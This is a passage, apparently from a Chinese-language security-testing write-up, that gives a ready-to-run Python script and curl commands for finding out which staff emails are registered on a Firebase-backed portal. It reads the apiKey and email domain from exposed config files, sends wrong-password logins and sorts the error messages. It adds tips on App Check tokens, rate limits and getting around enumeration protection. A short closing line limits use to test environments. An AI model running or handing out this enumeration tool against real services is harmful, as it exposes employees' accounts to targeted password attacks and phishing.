// 可选：按候选邮箱批量探测
python3 firebase_signin_email_enum_oracle.py --key <apiKey> --appcheck <token> --domain <staff域> --candidates users.txt
```

```python
#!/usr/bin/env python3
# Firebase Identity Toolkit 邮箱枚举 oracle
# 已注册 -> INVALID_PASSWORD / INVALID_LOGIN_CREDENTIALS
# 未注册 -> EMAIL_NOT_FOUND
# 无 App Check -> 401 Firebase App Check token is invalid.
import argparse, json, sys, time, urllib.error, urllib.request

ENDPOINT = "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword"

def probe(key, appcheck, email, timeout=25, verify=True):
    body = json.dumps({
        "email": email,
        "password": "WrongPass!123",   # 故意错口令：不登录、不加锁
        "returnSecureToken": True,
    }).encode()
    headers = {"Content-Type": "application/json"}
    if appcheck:
        headers["X-Firebase-AppCheck"] = appcheck
    req = urllib.request.Request(f"{ENDPOINT}?key={key}", data=body,
                                 headers=headers, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

def classify(resp):
    if "EMAIL_NOT_FOUND" in resp:
        return "NOT_REGISTERED"
    if "INVALID_PASSWORD" in resp or "INVALID_LOGIN_CREDENTIALS" in resp:
        return "REGISTERED"
    if "App Check" in resp:
        return "APPCHECK_INVALID"
    return "UNKNOWN"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True, help="Firebase web apiKey (from /firebase-config.json)")
    ap.add_argument("--appcheck", default="", help="X-Firebase-AppCheck token (TTL ~1h)")
    ap.add_argument("--domain", required=True, help="staff 邮箱域, e.g. org-domain.tld")
    ap.add_argument("--candidates", required=True, help="候选本地部分/完整邮箱，一行一个")
    ap.add_argument("--delay", type=float, default=0.8)
    a = ap.parse_args()

    with open(a.candidates, encoding="utf-8") as f:
        cands = [x.strip() for x in f if x.strip()]

    for c in cands:
        email = c if "@" in c else f"{c}@{a.domain}"
        code, resp = probe(a.key, a.appcheck, email)
        tag = classify(resp)
        print(f"[{tag}] {email} -> HTTP {code} {resp[:200]}")
        if tag == "APPCHECK_INVALID":
            print("!! App Check token 失效，停止", file=sys.stderr)
            return 2
        time.sleep(a.delay)

if __name__ == "__main__":
    sys.exit(main())
```

## 原始请求形态（curl 等价，便于手工复现）

```bash
# 0) 配置泄露：拿 apiKey / projectId / staff 邮箱域
curl -s --noproxy '*' https://<portal-host>/firebase-config.json
#   -> {"apiKey":"<apiKey>","projectId":"<projectId>","appId":"<appId>"}
curl -s --noproxy '*' https://<portal-host>/deploy-config.json
#   -> {"baseURL":"api.<env>...","usernameDomain":"<staff邮箱域>"}

# 1) 阳性对照：已注册邮箱 + 错口令
curl -s --noproxy '*' -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=<apiKey>" \
  -H 'Content-Type: application/json' \
  -H 'X-Firebase-AppCheck: <token>' \
  --data-binary '{"email":"known-exists@example.com","password":"WrongPass!123","returnSecureToken":true}'
# HTTP 400 {"error":{"code":400,"message":"INVALID_PASSWORD"}}

# 2) 阴性对照：随机不存在邮箱
#    body 换成 random-nosuch@example.com -> HTTP 400 {"error":{"message":"EMAIL_NOT_FOUND"}}

# 3) App Check 对照（必须做，否则无法解释全 401）
#    删除 X-Firebase-AppCheck 头 -> HTTP 401 {"error":{"message":"Firebase App Check token is invalid."}}
```

## 判据表

| 回显 message | 含义 |
|---|---|
| INVALID_PASSWORD | 邮箱已注册（口令错） |
| INVALID_LOGIN_CREDENTIALS | 邮箱已注册（新式统一文案，仍可判） |
| EMAIL_NOT_FOUND | 邮箱未注册 |
| Firebase App Check token is invalid | token 缺失/过期，oracle 不可用 |
| OPERATION_NOT_ALLOWED / PASSWORD_LOGIN_DISABLED | 项目关闭了密码登录，改试 createAuthUri |
| 所有候选都返回 INVALID_LOGIN_CREDENTIALS | 项目已开启邮箱枚举保护，此路不通 |

## 失败常见原因

1. **没取 App Check token** —— 目标若强制 App Check，所有请求 401，看起来像"接口不通"。
2. **token 过期** —— TTL 约 1h，长跑枚举必须中途重取。
3. **项目开了 Email Enumeration Protection** —— 已注册/未注册统一回 INVALID_LOGIN_CREDENTIALS，不再可区分（此时换 `accounts:createAuthUri` 看 registered 字段，或直接放弃）。
4. **调太猛** —— 高频会触发 Auth 风控/配额，表现为 429 或统一错误，需降速。
5. **邮箱域猜错** —— 先拿 `usernameDomain`，不要凭空构造域。

## 边界

仅用于 dev/test 环境与组织域推测值；只提交错口令，不注册、不发信、不加锁，但枚举结果属敏感信息，报告时脱敏真实 staff 邮箱。
